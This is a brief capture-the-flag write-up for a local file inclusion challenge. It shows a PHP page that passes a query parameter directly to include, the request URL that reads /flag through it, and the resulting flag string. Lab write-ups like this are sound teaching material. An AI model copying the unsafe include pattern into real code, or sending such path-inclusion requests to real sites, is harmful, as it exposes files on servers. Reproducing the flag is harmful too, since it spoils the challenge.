# Solving lfi

`pageview.php` passes the `page` query parameter directly to PHP's `include`:

```php
include $_GET['page'];
```

The flag is stored at `/flag` inside the container. Use an absolute path:

```text
http://chall.agrihack.my.id:32003/pageview.php?page=/flag
```

The contents of `/flag` are included in the response.

Flag: `agrihack{easy_local_file_inclusion}`
